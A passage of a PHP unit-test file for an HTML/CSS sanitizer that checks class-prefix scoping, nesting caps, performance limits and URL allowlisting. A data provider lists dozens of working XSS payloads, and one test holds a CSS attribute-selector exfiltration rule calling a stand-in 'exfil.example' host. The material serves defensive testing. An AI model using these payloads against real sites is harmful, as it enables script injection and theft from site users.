            $this->fail('Expected rejection for unprefixed CSS classes.');
        } catch (InvalidArgumentException $e) {
            $this->assertStringContainsString('.site-header', $e->getMessage());
            $this->assertStringContainsString('.site-btn', $e->getMessage());
        }

        // 3. Unscoped leftover CSS selectors (`body`, `h1`, `:root`, `:not(.ohc-root)`) rejected.
        try {
            $this->sanitizer->sanitize(
                new DialectPayload('<div class="ohc-root">x</div>', '', 'body { margin: 0; } h1 { color: red; } :root { --x: 1; } :not(.ohc-root) { display: none; }')
            );
            $this->fail('Expected rejection for unscoped leftover selectors.');
        } catch (InvalidArgumentException $e) {
            $this->assertStringContainsString('body', $e->getMessage());
            $this->assertStringContainsString('h1', $e->getMessage());
            $this->assertStringContainsString(':root', $e->getMessage());
            $this->assertStringContainsString(':not(.ohc-root)', $e->getMessage());
        }

        // 4. Unprefixed @keyframes rejected.
        try {
            $this->sanitizer->sanitize(
                new DialectPayload('<div class="ohc-root">x</div>', '@keyframes spin { from { opacity: 0; } to { opacity: 1; } }')
            );
            $this->fail('Expected rejection for unprefixed @keyframes.');
        } catch (InvalidArgumentException $e) {
            $this->assertStringContainsString('@keyframes spin', $e->getMessage());
        }

        // 5. Custom requiredPrefix accepted and enforced; invalid prefix rejected.
        $custom = $this->sanitizer->sanitize(
            new DialectPayload('<div class="site-hero">ok</div>', '.site-hero { color: navy; }'),
            ['requiredPrefix' => 'site-']
        );
        $this->assertStringContainsString('site-hero', $custom->css);

        $this->expectException(InvalidArgumentException::class);
        $this->sanitizer->sanitize(new DialectPayload('<div class="ohc-a">x</div>'), ['requiredPrefix' => 'nohyphen']);
    }

    public function testHtmlFixpointRejectionWhenRoundsAreExhausted(): void
    {
        $this->expectException(InvalidArgumentException::class);
        $this->expectExceptionMessage('fixpoint');

        // Dirty input needs at least 2 passes (transform + confirm fixpoint); cap at 1 rejects it.
        $this->sanitizer->sanitize(
            new DialectPayload('<div><script>alert(1)</script><p>hi</p></div>'),
            ['maxFixpointRounds' => 1]
        );
    }

    public function testDialectGrammarMediaPrefixesKeyframesValidationAndCustomPropertyBraces(): void
    {
        $dialectCss = <<<'CSS'
.ohc-hero { display: flex; --x: {a:b}; gap: 16px; }
.ohc-card:hover .ohc-img { transform: scale(1.05); }
.md\:flex { display: flex; }
.w-1\/2::before { content: "a, b { c }"; }
.ohc-a, .ohc-b { color: navy; }
h1 { font-size: 32px; }
#banner { background: #000; }
:root { --brand: #123456; }
@media (max-width: 1119px) {
  .ohc-hero { gap: 12px; }
  h2 { font-size: 20px; }
}
@media screen and (max-width: 767px) {
  .ohc-hero { flex-direction: column; }
}
@media only all and (max-width: 479px) {
  .ohc-hero { padding: 4px; }
}
@media (max-width: 767.98px) {
  .ohc-hero { padding: 8px; }
}
@media (min-width: 768px) {
  .ohc-hero { display: grid; }
}
@keyframes ohc-kf-spin {
  from { opacity: 0; }
  50% { opacity: 0.5; }
  .evil { color: red; }
  to { opacity: 1; }
}
@font-face {
  font-family: "CustomSans";
  src: url("https://cdn.example.com/font.woff2");
}
@supports (display: grid) {
  .ohc-hero { display: grid; }
}
CSS;

        $result = $this->sanitizer->sanitize(
            new DialectPayload('<div class="ohc-hero">hi</div>', $dialectCss),
            ['requiredPrefix' => null]
        );

        // L4: Custom property with `{a:b}` stays intact in dialect CSS.
        $this->assertStringContainsString('.ohc-hero { display: flex; --x: {a:b}; gap: 16px; }', $result->css);
        $this->assertStringContainsString('.md\\:flex { display: flex; }', $result->css);
        $this->assertStringContainsString('.w-1\\/2::before { content: "a, b { c }"; }', $result->css);

        // L3: `screen and (max-width: 767px)` and `only all and (max-width: 479px)` stay in dialect CSS.
        $this->assertStringContainsString('@media (max-width: 1119px)', $result->css);
        $this->assertStringContainsString('@media (max-width: 767px)', $result->css);
        $this->assertStringContainsString('@media (max-width: 479px)', $result->css);

        // 767.98 rounds to 768 (unregistered) -> leftover; min-width -> leftover.
        $this->assertStringNotContainsString('767.98', $result->css);
        $this->assertStringContainsString('@media (max-width: 767.98px)', $result->leftoverCss);
        $this->assertStringContainsString('@media (min-width: 768px)', $result->leftoverCss);

        // L2: `@keyframes` keeps `from`, `50%`, `to`, drops `.evil`.
        $this->assertStringContainsString('@keyframes ohc-kf-spin', $result->css);
        $this->assertStringContainsString('50% { opacity: 0.5; }', $result->css);
        $this->assertStringNotContainsString('.evil', $result->css);
        $this->assertStringNotContainsString('.evil', $result->leftoverCss);

        // Non-dialect rules moved to leftover.
        $this->assertStringContainsString('.ohc-a, .ohc-b { color: navy; }', $result->leftoverCss);
        $this->assertStringContainsString('h1 { font-size: 32px; }', $result->leftoverCss);
        $this->assertStringContainsString('h2 { font-size: 20px; }', $result->leftoverCss);
        $this->assertStringContainsString('@font-face', $result->leftoverCss);
        $this->assertStringContainsString('@supports (display: grid)', $result->leftoverCss);
    }

    public function testCssAtRuleNestingDepthCapAndRuleCountCap(): void
    {
        // Depth 8 is allowed.
        $depth8 = str_repeat('@supports (a:b){', 8) . '.ohc-a{color:red}' . str_repeat('}', 8);
        $ok = $this->sanitizer->sanitize(new DialectPayload('<div class="ohc-a">x</div>', '', $depth8));
        $this->assertStringContainsString('.ohc-a { color: red; }', $ok->leftoverCss);

        // Depth 9 is rejected.
        $depth9 = str_repeat('@supports (a:b){', 9) . '.ohc-a{color:red}' . str_repeat('}', 9);
        try {
            $this->sanitizer->sanitize(new DialectPayload('<div class="ohc-a">x</div>', '', $depth9));
            $this->fail('Expected InvalidArgumentException at nesting depth 9.');
        } catch (InvalidArgumentException $e) {
            $this->assertStringContainsString('depth', strtolower($e->getMessage()));
        }

        // Configurable rule count cap rejects excess rules.
        $elevenRules = str_repeat('.ohc-x { color: red; } ', 11);
        try {
            $this->sanitizer->sanitize(new DialectPayload('<div class="ohc-x">x</div>', $elevenRules), ['maxCssRules' => 10]);
            $this->fail('Expected InvalidArgumentException when exceeding maxCssRules.');
        } catch (InvalidArgumentException $e) {
            $this->assertStringContainsString('rule count', strtolower($e->getMessage()));
        }
    }

    public function testPerformanceBudgetFor8000DeepNestingAndTwoMegabyteStylesheet(): void
    {
        // 1. 8000-deep nested @supports and @media must reject cleanly in < 1s and < 64 MB.
        foreach ([
            str_repeat('@supports (a:b){', 8000) . '.a{color:red}' . str_repeat('}', 8000),
            str_repeat('@media (min-width:1px){', 8000) . '.a{color:red}' . str_repeat('}', 8000),
        ] as $deepCss) {
            $memBefore = memory_get_usage(true);
            $t0 = microtime(true);
            $rejected = false;
            try {
                $this->sanitizer->sanitize(new DialectPayload('<p>x</p>', $deepCss));
            } catch (InvalidArgumentException) {
                $rejected = true;
            }
            $elapsed = microtime(true) - $t0;
            $memDeltaMb = (memory_get_usage(true) - $memBefore) / 1048576;

            $this->assertTrue($rejected, '8000-deep CSS must be rejected.');
            $this->assertLessThan(1.0, $elapsed, '8000-deep CSS exceeded 1s.');
            $this->assertLessThan(64.0, $memDeltaMb, '8000-deep CSS exceeded 64 MB.');
        }

        // 2. Pathological 200k repeated url( and 70k unclosed comments must stay linear.
        $tUrl = microtime(true);
        $this->sanitizer->sanitize(new DialectPayload('<p>x</p>', '.ohc-a{b:' . str_repeat('url(', 200000) . '}'));
        $this->assertLessThan(1.0, microtime(true) - $tUrl, '200k url( exceeded 1s.');

        // 3. Realistic ~2 MiB stylesheet must complete in < 1s and < 64 MB.
        $chunk = ".ohc-card-%05d { display: flex; flex-direction: column; gap: 12px; padding: 16px 24px; background: #ffffff; border: 1px solid #e5e7eb; border-radius: 8px; }\n";
        $parts = [];
        $bytes = 0;
        $idx = 0;
        while ($bytes < 2090000) {
            $rule = sprintf($chunk, $idx++);
            $parts[] = $rule;
            $bytes += strlen($rule);
        }
        $twoMbCss = implode('', $parts);
        $this->assertGreaterThan(2000000, strlen($twoMbCss));

        gc_collect_cycles();
        $memBefore = memory_get_usage();
        $t0 = microtime(true);
        $res = $this->sanitizer->sanitize(new DialectPayload('<div class="ohc-card-00000">hi</div>', $twoMbCss));
        $elapsed = microtime(true) - $t0;
        $memDeltaMb = (memory_get_usage() - $memBefore) / 1048576;

        $this->assertNotSame('', $res->css);
        $this->assertLessThan(1.0, $elapsed, sprintf('2 MiB stylesheet took %.3fs (>= 1s).', $elapsed));
        $this->assertLessThan(64.0, $memDeltaMb, sprintf('2 MiB stylesheet used %.2f MB (>= 64 MB).', $memDeltaMb));
    }

    public function testSanitizerFindingSamplePreservesRawTruncatedValueForCallerEscaping(): void
    {
        $raw = '<iframe src="https://evil.example/' . str_repeat('a', 150) . '"></iframe>';
        $result = $this->sanitizer->sanitize(new DialectPayload('<div>' . $raw . '</div>'));

        $finding = $this->findByType($result->findings, 'removed_iframe');
        $this->assertNotNull($finding);
        $this->assertStringStartsWith('<iframe src="', $finding->sample);
        $this->assertLessThanOrEqual(120, strlen($finding->sample));
        $this->assertStringEndsWith('...', $finding->sample);
    }

    public function testPreservesSafeDataImageUrlsAndSiblingAfterVoidEmbedAndStrayDiv(): void
    {
        $html = '</div><script>alert(1)</script>'
            . '<embed src="https://evil.test/movie.swf">'
            . '<p>Sibling survives</p>'
            . '<img src="data:image/png;base64,iVBORw0KGgo=" alt="pixel">';

        $result = $this->sanitizer->sanitize(new DialectPayload($html));

        $this->assertStringNotContainsString('<script', strtolower($result->html));
        $this->assertStringNotContainsString('<embed', strtolower($result->html));
        $this->assertStringContainsString('<p>Sibling survives</p>', $result->html);
        $this->assertStringContainsString('src="data:image/png;base64,iVBORw0KGgo="', $result->html);
    }

    #[DataProvider('xssCorpusProvider')]
    public function testVendorReparseOracleNeutralizesFullXssCorpus(
        string $html,
        string $css = '',
        string $leftoverCss = '',
        bool $expectRejection = false
    ): void {
        if ($expectRejection) {
            $this->expectException(InvalidArgumentException::class);
            $this->sanitizer->sanitize(new DialectPayload($html, $css, $leftoverCss), ['requiredPrefix' => null]);
            return;
        }

        $result = $this->sanitizer->sanitize(new DialectPayload($html, $css, $leftoverCss), ['requiredPrefix' => null]);

        // 1. Replay Oxygen 6.2.3 vendor parse_fragment() + inspect entire DOM & styles.
        $oracle = VendorReparse::replayAndInspect($result->html, $result->css, $result->leftoverCss);
        $this->assertSame(
            [],
            $oracle['violations'],
            'VendorReparse violations for payload: ' . implode('; ', $oracle['violations'])
        );

        // 2. Assert fixpoint stability on sanitised HTML.
        $secondPass = $this->sanitizer->sanitize(new DialectPayload($result->html, $result->css, $result->leftoverCss), ['requiredPrefix' => null]);
        $this->assertSame($result->html, $secondPass->html, 'Sanitised HTML is not a fixpoint.');
    }

    /**
     * 65+ adversarial XSS vectors spanning C3 PoCs and broad attack classes:
     * comments, CDATA, CSS </style> breakouts, attribute tricks, SVG/SMIL,
     * MathML, URL obfuscation, srcset, meta/base/form/formaction, raw-text tags.
     *
     * @return array<string, array{0: string, 1?: string, 2?: string, 3?: bool}>
     */
    public static function xssCorpusProvider(): array
    {
        return [
            // --- Comments & CDATA (B1) ---
            '01 cdata comment splice (C3 B1)' => ['<div><!-- -]]>-><img src=x onerror=alert(1)> --></div>'],
            '02 cdata inside comment' => ['<!-- a ]]> --><p>ok</p>'],
            '03 html5 abrupt empty comment' => ['<!--><img src=x onerror=alert(2)>-->'],
            '04 html5 abrupt 3-dash comment' => ['<!---><img src=x onerror=alert(3)>-->'],
            '05 html5 bang comment close' => ['<!-- --!><img src=x onerror=alert(4)>-->'],
            '06 p abrupt comment (C3 B1)' => ['<p>hi<!--><img src=x onerror=alert(2)>--></p>'],
            '07 comment dashdash bang' => ['<p>a<!-- x --!-><img src=x onerror=alert(45)>--></p>'],
            '08 cdata in html p' => ['<p>a<![CDATA[><img src=x onerror=alert(42)>]]></p>'],
            '09 nested cdata markers' => ['<div><![CD<![CDATA[ATA[<img src=x onerror=alert(1)>]]]></div>'],
            '10 cdata in svg text' => ['<svg><text><![CDATA[<script>alert(1)</script>]]></text></svg>'],
            '11 processing instruction php' => ['<?php echo 1 ?><p>x</p>'],
            '12 xml processing instruction' => ['<?xml-stylesheet type="text/xsl" href="https://evil.test/x.xsl"?><p>x</p>'],
            '13 bogus bang markup' => ['<p>a<!foo><img src=x onerror=alert(40)></p>'],
            '14 bogus endtag smuggling' => ['<p>a</3 x="><img src=x onerror=alert(41)>"></p>'],

            // --- CSS </style> breakout & CDATA (B2) ---
            '15 css nested </style> breakout (C3 B2)' => ['<p>x</p>', '.a { content: "</sty</sty</style>le>le><img src=x onerror=alert(31)>"; }'],
            '16 css cdata breakout dialect (C3 B2)' => ['<p>x</p>', '.a { content: "</sty<![CDATA[le><img src=x onerror=alert(32)>"; }', '', true],
            '17 css cdata closer selector (C3 B2)' => ['<p>x</p>', '.a { color: red; } </sty]]>le><img src=x onerror=alert(33)> .b{color:blue}', '', true],
            '18 css custom prop </style>' => ['<p>x</p>', '.a { --x: </style><img src=x onerror=alert(34)>; }'],
            '19 css hex-escaped javascript url' => ['<p>x</p>', '.a { background: url(\\6a avascript:alert(1)); }'],
            '20 css cdata inside url' => ['<p>x</p>', '.a { background: url(java<![CDATA[script:alert(1)); }', '', true],
            '21 css html comment reassembly' => ['<p>x</p>', '.a { content: "<!<!---->--"; }'],
            '22 leftover nested </style>' => ['<p>x</p>', '', '.a{content:"</sty</sty</style>le>le><img src=x onerror=alert(1)>"}'],
            '23 leftover cdata' => ['<p>x</p>', '', '.a{content:"</sty<![CDATA[le>"}', true],
            '24 leftover escaped @import js' => ['<p>x</p>', '', '@import url("java\\73 cript:alert(1)");'],
            '25 css expression escaped' => ['<p>x</p>', '.a { width: e\\78 pression(alert(1)); }'],
            '26 css behavior escaped' => ['<p>x</p>', '.a { b\\65 havior: url(xss.htc); }'],
            '27 css moz-binding escaped' => ['<p>x</p>', '.a { -\\6d oz-binding: url(xbl.xml#xss); }'],
            '28 css selector script tag' => ['<p>x</p>', '</style><script>alert(3)</script> { color: red; }'],

            // --- Raw-text / RCDATA / void element tricks ---
            '29 textarea attr smuggling' => ['<textarea><b title="</textarea><img src=x onerror=alert(5)>"></b></textarea>'],
            '30 xmp attr smuggling (L1)' => ['<xmp><b title="</xmp><img src=x onerror=alert(6)>"></b></xmp>'],
            '31 noembed attr smuggling' => ['<noembed><b title="</noembed><img src=x onerror=alert(7)>"></b></noembed>'],
            '32 noframes attr smuggling' => ['<noframes><b title="</noframes><img src=x onerror=alert(8)>"></b></noframes>'],
            '33 iframe text smuggling' => ['<iframe><b title="</iframe><img src=x onerror=alert(9)>"></b></iframe>'],
            '34 plaintext defacement (L1)' => ['<plaintext><img src=x onerror=alert(24)>'],
            '35 select style img' => ['<select><style></style><img src=x onerror=alert(25)></select>'],
            '36 embed child lifting' => ['<embed src=x><img src=x onerror=alert(27)></embed>'],
            '37 noscript xss' => ['<noscript><img src=x onerror=alert(1)></noscript>'],
            '38 template script' => ['<template><script>alert(1)</script></template>'],

            // --- SVG & SMIL (H1) ---
            '39 svg animate href to (C3 H1)' => ['<svg><a><animate attributeName=href to=javascript:alert(10) /><text y=20>click</text></a></svg>'],
            '40 svg set href to (C3 H1)' => ['<svg><a><set attributeName=href to=javascript:alert(11) /><text y=20>click</text></a></svg>'],
            '41 svg animate href values (C3 H1)' => ['<svg><a><animate attributeName=href values=javascript:alert(12) /><text>c</text></a></svg>'],
            '42 svg animate xlink:href (C3 H1)' => ['<svg><a xlink:href=#x><animate attributeName=xlink:href from=javascript:alert(13) to=javascript:alert(13) /><text>c</text></a></svg>'],
            '43 svg animate entity-obfuscated href' => ['<svg><a><animate attributeName="&#104;ref" values="java&#x09;script:alert(1)" /></a></svg>'],
            '44 svg animate onbegin handler' => ['<svg><rect><animate onbegin="alert(1)" attributeName="width" from="0" to="10" /></rect></svg>'],
            '45 svg animatetransform onclick target' => ['<svg><rect><animateTransform attributeName="onclick" to="alert(1)" /></rect></svg>'],
            '46 svg animatemotion js value' => ['<svg><rect><animateMotion by="javascript:alert(1)" /></rect></svg>'],
            '47 svg handler mixed case' => ['<svg onLoad=alert(26)><rect/></svg>'],
            '48 svg feImage javascript href' => ['<svg><feImage href=javascript:alert(28)/></svg>'],
            '49 svg script data href' => ['<svg><script href=data:,alert(29)></script></svg>'],
            '50 svg foreignObject xss' => ['<svg><foreignObject><img src=x onerror=alert(1)></foreignObject></svg>'],
            '51 svg xlink:href js' => ['<svg><a xlink:href="javascript:alert(43)"><text>c</text></a></svg>'],
            '52 svg XLINK:HREF uppercase js' => ['<svg><a XLINK:HREF="javascript:alert(44)"><text>c</text></a></svg>'],
            '53 svg title containing script' => ['<svg><title><script>alert(1)</script>Safe</title></svg>'],
            '54 svg style url javascript' => ['<svg><rect style="fill:url(javascript:alert(1))"/></svg>'],
            '55 svg style escaped expression' => ['<svg><circle style="width:e\\78 pression(alert(1))"/></svg>'],
            '56 svg external use' => ['<svg><use xlink:href="https://evil.test/x.svg#id"/></svg>'],

            // --- MathML ---
            '57 math mtext href js' => ['<math><mtext href=javascript:alert(14)>x</mtext></math>'],
            '58 math mi xlink:href js' => ['<math><mi xlink:href="javascript:alert(1)">x</mi></math>'],
            '59 math annotation-xml script' => ['<math><annotation-xml><script>alert(1)</script></annotation-xml></math>'],
            '60 math mglyph src js' => ['<math><mglyph src="javascript:alert(1)"/></math>'],

            // --- Attribute tricks & markers ---
            '61 img slash onerror' => ['<img/src=x/onerror=alert(18)>'],
            '62 uppercase ONCLICK' => ['<div ONCLICK=alert(19)>x</div>'],
            '63 namespaced on* attrs' => ['<div xlink:onclick=alert(20) foo:onmouseover=alert(20)>x</div>'],
            '64 iframe uppercase SRCDOC' => ['<iframe SRCDOC="<script>alert(30)</script>"></iframe>'],
            '65 div data=javascript' => ['<div data=javascript:alert(23)>x</div>'],
            '66 bd-loop vendor markers (M2)' => ['<div bd-loop="posts" bd-limit="999"><h3 bd-bind="title">t</h3></div>'],

            // --- URL obfuscation, srcset, meta/base/form/formaction ---
            '67 formaction tab+colon entity' => ['<form><button formaction=JaVa&#x09;Script&colon;alert(15)>x</button></form>'],
            '68 href &colon; entity' => ['<a href="javascript&colon;alert(16)">x</a>'],
            '69 href &NewLine; entity' => ['<a href="jav&NewLine;ascript:alert(17)">x</a>'],
            '70 href control char prefix' => ["<a href=\"\x01javascript:alert(1)\">x</a>"],
            '71 href semicolonless decimal entity' => ['<a href="&#0000106avascript:alert(1)">x</a>'],
            '72 href vbscript' => ['<a href="vbscript:msgbox(1)">x</a>'],
            '73 srcset js + data svg with comma' => ['<img src=a.png srcset="javascript:alert(21) 1x, data:image/svg+xml,<svg onload=alert(1)> 2x">'],
            '74 meta refresh js' => ['<div><meta http-equiv=refresh content="0;url=javascript:alert(22)"></div>'],
            '75 base tag hijack' => ['<base href=https://evil.example/><a href=x>x</a>'],
            '76 form action data html base64' => ['<form action="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="><button>go</button></form>'],
            '77 href data text/xml xhtml script' => ['<a href="data:text/xml,<x:script xmlns:x=\'http://www.w3.org/1999/xhtml\'>alert(1)</x:script>">x</a>'],
            '78 img src file scheme' => ['<img src="file:///etc/passwd" alt="x">'],
            '79 a href blob scheme' => ['<a href="blob:https://evil.example/1234">x</a>'],
        ];
    }

    /**
     * Regression for C6 H1:
     * Protocol-relative //host URLs normalize to https://, image-set() / -webkit-image-set() / src()
     * are validated like url(), and @import is restricted to the filterable web-font host allowlist.
     */
    public function testH1NormalizesProtocolRelativeValidatesImageSetAndAllowlistsImports(): void
    {
        $html = '<div class="ohc-root">'
            . '<a href="//evil.example/a">link</a>'
            . '<img src="//cdn.example/img.png" srcset="//s1.example/a.png 1x, //s2.example/b.png 2x">'
            . '<video poster="//vid.example/p.jpg"></video>'
            . '<form action="//form.example/submit"><button formaction="//btn.example/go">Go</button></form>'
            . '<svg><a href="//svg.example/link"><text>t</text></a></svg>'
            . '</div>';

        $css = '.ohc-root{'
            . 'background-image:url("//bg.example/1.png");'
            . 'mask-image:image-set("//im1.example/a.png" 1x, url("//im2.example/b.png") 2x);'
            . 'cursor:-webkit-image-set("//cur.example/c.png" 1x),auto;'
            . 'content:src("//src.example/d.png");'
            . '}'
            . '.ohc-bad{'
            . 'background-image:image-set("javascript:alert(1)" 1x);'
            . 'mask-image:-webkit-image-set("data:image/svg+xml,<svg onload=alert(1)></svg>" 1x);'
            . 'content:src("javascript:alert(2)");'
            . '}';

        $leftover = '@import url("https://fonts.googleapis.com/css2?family=Inter&display=swap");' . "\n"
            . '@import url("//fonts.bunny.net/css?family=inter:400");' . "\n"
            . '@import url("https://evil.example/theme.css");' . "\n"
            . '@import "//evil2.example/steal.css";' . "\n"
            . '@import url("http://fonts.googleapis.com/css?family=Insecure");' . "\n"
            . '@font-face{font-family:Demo;src:url("//font.example/f.woff2") format("woff2");}';

        $res = $this->sanitizer->sanitize(new DialectPayload($html, $css, $leftover), ['requiredPrefix' => 'ohc-']);

        // Protocol-relative URLs normalized to explicit https:// in HTML and CSS
        $this->assertStringContainsString('href="https://evil.example/a"', $res->html);
        $this->assertStringContainsString('src="https://cdn.example/img.png"', $res->html);
        $this->assertStringContainsString('https://s1.example/a.png 1x', $res->html);
        $this->assertStringContainsString('https://s2.example/b.png 2x', $res->html);
        $this->assertStringContainsString('poster="https://vid.example/p.jpg"', $res->html);
        $this->assertStringContainsString('action="https://form.example/submit"', $res->html);
        $this->assertStringContainsString('formaction="https://btn.example/go"', $res->html);
        $this->assertStringContainsString('https://bg.example/1.png', $res->css);
        $this->assertStringContainsString('https://im1.example/a.png', $res->css);
        $this->assertStringContainsString('https://im2.example/b.png', $res->css);
        $this->assertStringContainsString('https://cur.example/c.png', $res->css);
        $this->assertStringContainsString('https://src.example/d.png', $res->css);
        $this->assertStringNotContainsString('"//', $res->css);
        $this->assertStringNotContainsString('"//', $res->leftoverCss);

        // Unsafe image-set() / -webkit-image-set() / src() neutralized
        $this->assertStringNotContainsString('javascript:', strtolower($res->css));
        $this->assertStringNotContainsString('onload', strtolower($res->css));

        // @import allowlist: fonts.googleapis.com (https) and //fonts.bunny.net (-> https) kept;
        // evil.example, //evil2.example, and insecure http://fonts.googleapis.com stripped!
        $this->assertStringContainsString('https://fonts.googleapis.com/css2?family=Inter', $res->leftoverCss);
        $this->assertStringContainsString('https://fonts.bunny.net/css?family=inter:400', $res->leftoverCss);
        $this->assertStringNotContainsString('evil.example', $res->leftoverCss);
        $this->assertStringNotContainsString('evil2.example', $res->leftoverCss);
        $this->assertStringNotContainsString('http://fonts.googleapis.com', $res->leftoverCss);
        $this->assertStringContainsString('https://font.example/f.woff2', $res->leftoverCss);

        $disallowedImport = $this->findByType($res->findings, 'stripped_disallowed_import');
        $this->assertNotNull($disallowedImport);
        $this->assertSame(2, $disallowedImport->count);
        $this->assertNotNull($this->findByType($res->findings, 'stripped_unsafe_css'));

        // Filter oxy_html_converter_allowed_import_hosts can extend the allowlist
        add_filter(
            'oxy_html_converter_allowed_import_hosts',
            static fn (array $hosts): array => array_merge($hosts, ['fonts.custom.example'])
        );
        $filtered = $this->sanitizer->sanitize(
            new DialectPayload('<div class="ohc-a">x</div>', '', '@import url("https://fonts.custom.example/f.css");'),
            ['requiredPrefix' => 'ohc-']
        );
        $this->assertStringContainsString('https://fonts.custom.example/f.css', $filtered->leftoverCss);
        $this->assertNull($this->findByType($filtered->findings, 'stripped_disallowed_import'));
        remove_all_filters();

        // Attribute-selector exfiltration via image-set() with //host is normalized and flagged
        $exfil = $this->sanitizer->sanitize(
            new DialectPayload('<div class="ohc-a">x</div>', '', '.ohc-a[data-tok^="a"]{background-image:image-set("//exfil.example/a" 1x);}'),
            ['requiredPrefix' => 'ohc-']
        );
        $this->assertStringContainsString('https://exfil.example/a', $exfil->leftoverCss);
        $this->assertNotNull($this->findByType($exfil->findings, 'css_attr_selector_external_url'));
    }

    /**
     * Regression for C6 M4 & L6 (all prefix-poc.php vectors):
     * Complex selector subject scoping, sibling combinators, :is/:where/:not/:has,
     * nesting &, @scope/@layer/media root subjects, unbalanced parens/brackets,
     * and @property/@counter-style prefixing.
     */
    #[DataProvider('c6PrefixBypassProvider')]
    public function testM4AndL6RejectUnscopedSelectorsAndUnprefixedGlobalAtRules(string $css, string $leftoverCss = ''): void
    {
        $this->expectException(InvalidArgumentException::class);
        $this->sanitizer->sanitize(
            new DialectPayload('<div class="ohc-a">x</div>', $css, $leftoverCss),
            ['requiredPrefix' => 'ohc-']
        );
    }

    /**
     * @return array<string, array{0: string, 1?: string}>
     */
    public static function c6PrefixBypassProvider(): array
    {
        return [
            'sibling universal (~ *)' => ['.ohc-a ~ * { color: red; }'],
            'adjacent sibling type (+ p)' => ['.ohc-a + p { color: red; }'],
            'unbalanced close paren' => ['.ohc-a), body { color: red; }'],
            'unbalanced close bracket' => ['.ohc-a], body { color: red; }'],
            'nested @scope body' => ['@scope (.ohc-a) { body { color: red; } }'],
            'nested @layer body' => ['@layer base { body { color: red; } }'],
            'nested @media html' => ['@media all { html { color: red; } }'],
            ':is with unprefixed branch' => [':is(.ohc-a, body) { color: red; }'],
            ':where(body:has(.ohc-a))' => [':where(body:has(.ohc-a)) { color: red; }'],
            ':not(.ohc-a) unscoped' => ['p:not(.ohc-a) { color: red; }'],
            'nested & ~ * escape' => ['.ohc-a { & ~ * { color: red; } }'],
            'nested :not(&) escape' => ['.ohc-a { :not(&) { color: red; } }'],
            'nested :has(&) escape' => ['.ohc-a { body:has(&) { color: red; } }'],
            'leftover unprefixed body' => ['', 'body { background: #000; }'],
            'leftover @layer body' => ['', '@layer x { body { background: #000; } }'],
            'leftover @scope body' => ['', '@scope (.ohc-a) { body { background: #000; } }'],
            'leftover nested & ~ *' => ['', '.ohc-a { & ~ * { display: none; } }'],
            'unprefixed @keyframes' => ['@keyframes spin { from { opacity: 0; } to { opacity: 1; } }'],
            'unprefixed @property' => ['', '@property --global-x { syntax: "<color>"; inherits: false; initial-value: red; }'],
            'unprefixed @counter-style' => ['', '@counter-style custom-bullets { system: cyclic; symbols: "*"; }'],
        ];
    }

    public function testM4AndL6AllowProperlyScopedSelectorsPrefixedAtRulesAndDiscloseFontFace(): void
    {
        $css = '.ohc-a > p { color: red; }'
            . '.ohc-a .ohc-b { display: flex; }'
            . '.ohc-a ~ .ohc-b { margin-top: 8px; }'
            . ':is(.ohc-a, .ohc-b) > span { font-weight: 700; }'
            . '.ohc-a:has(> .ohc-b) { outline: 2px solid green; }';

        $leftover = '@property --ohc-accent { syntax: "<color>"; inherits: true; initial-value: #111; }'
            . '@counter-style ohc-dots { system: cyclic; symbols: "•"; }'
            . '@font-face { font-family: "DemoFont"; src: url("https://fonts.gstatic.com/s/demo.woff2") format("woff2"); }';

        $res = $this->sanitizer->sanitize(
            new DialectPayload('<div class="ohc-a"><p>ok</p></div>', $css, $leftover),
            ['requiredPrefix' => 'ohc-']
        );

        $this->assertStringContainsString('.ohc-a > p', $res->css);
        $this->assertStringContainsString('@property --ohc-accent', $res->leftoverCss);
        $this->assertStringContainsString('@counter-style ohc-dots', $res->leftoverCss);
        $fontFinding = $this->findByType($res->findings, 'declared_font_face');
        $this->assertNotNull($fontFinding);
        $this->assertSame(1, $fontFinding->count);
    }

    /**
     * Regression for C7 HIGH-1:
     * Nested `:is(&, *)`, `:where(&, footer)`, `:is(:is(&), *)`, `:is(&, :root)`,
     * nested `@layer`/`@media`/`@supports`/`@starting-style` nesting escapes,
     * `:nth-child(2 of &, footer)`, document-root inside `:is()/:where()`,
     * forgiving-list empty/malformed branches, and multi-level nesting escapes.
     */
    #[DataProvider('c7High1NestedBypassProvider')]
    public function testC7High1RejectsAllNestedSelectorScopingBypasses(string $css, string $leftoverCss = ''): void
    {
        $this->expectException(InvalidArgumentException::class);
        $this->sanitizer->sanitize(
            new DialectPayload('<div class="ohc-a"><span class="ohc-b">x</span></div>', $css, $leftoverCss),
            ['requiredPrefix' => 'ohc-']
        );
    }

    /**
     * @return array<string, array{0: string, 1?: string}>
     */
    public static function c7High1NestedBypassProvider(): array
    {
        return [
            'nested :is(&, *)' => ['', '.ohc-a { :is(&, *) { display: none !important; } }'],
            'nested :where(&, footer)' => ['', '.ohc-a { :where(&, footer) { display: none; } }'],
            'nested :where(&, header, nav)' => ['', '.ohc-a { :where(&, header, nav) { visibility: hidden; } }'],
            'nested :where(&, body)' => ['', '.ohc-a { :where(&, body) { background: rgb(1, 2, 3); } }'],
            'nested :is(&, :root)' => ['', '.ohc-a { :is(&, :root) { color: red; } }'],
            'nested :is(&, html)' => ['', '.ohc-a { :is(&, html) { color: red; } }'],
            'nested :is(&, #nav)' => ['', '.ohc-a { :is(&, #nav) { color: red; } }'],
            'nested :is(&, [data-x])' => ['', '.ohc-a { :is(&, [data-x]) { color: red; } }'],
            'nested :is(:is(&), *)' => ['', '.ohc-a { :is(:is(&), *) { color: red; } }'],
            'nested :where(:where(&), footer)' => ['', '.ohc-a { :where(:where(&), footer) { color: red; } }'],
            'nested :nth-child(2 of &, footer)' => ['', '.ohc-a { :nth-child(2 of &, footer) { color: red; } }'],
            'nested @layer :is(&, footer)' => ['', '.ohc-a { @layer x { :is(&, footer) { color: red; } } }'],
            'nested @media :is(&, footer)' => ['', '.ohc-a { @media all { :is(&, footer) { color: red; } } }'],
            'nested @supports :is(&, *)' => ['', '.ohc-a { @supports (display: block) { :is(&, *) { color: red; } } }'],
            'nested @starting-style :is(&, footer)' => ['', '.ohc-a { @starting-style { :is(&, footer) { color: red; } } }'],
            'nested @scope :is(&, footer)' => ['', '.ohc-a { @scope (.ohc-b) { :is(&, footer) { color: red; } } }'],
            'nested :is(body) doc root' => ['', '.ohc-a { :is(body) { color: red; } }'],
            'descendant :where(html, span)' => ['.ohc-a :where(html, span) { color: red; }'],
            'descendant :is(:root)' => ['.ohc-a :is(:root) { color: red; }'],
            'top-level &' => ['', '& { color: red; }'],
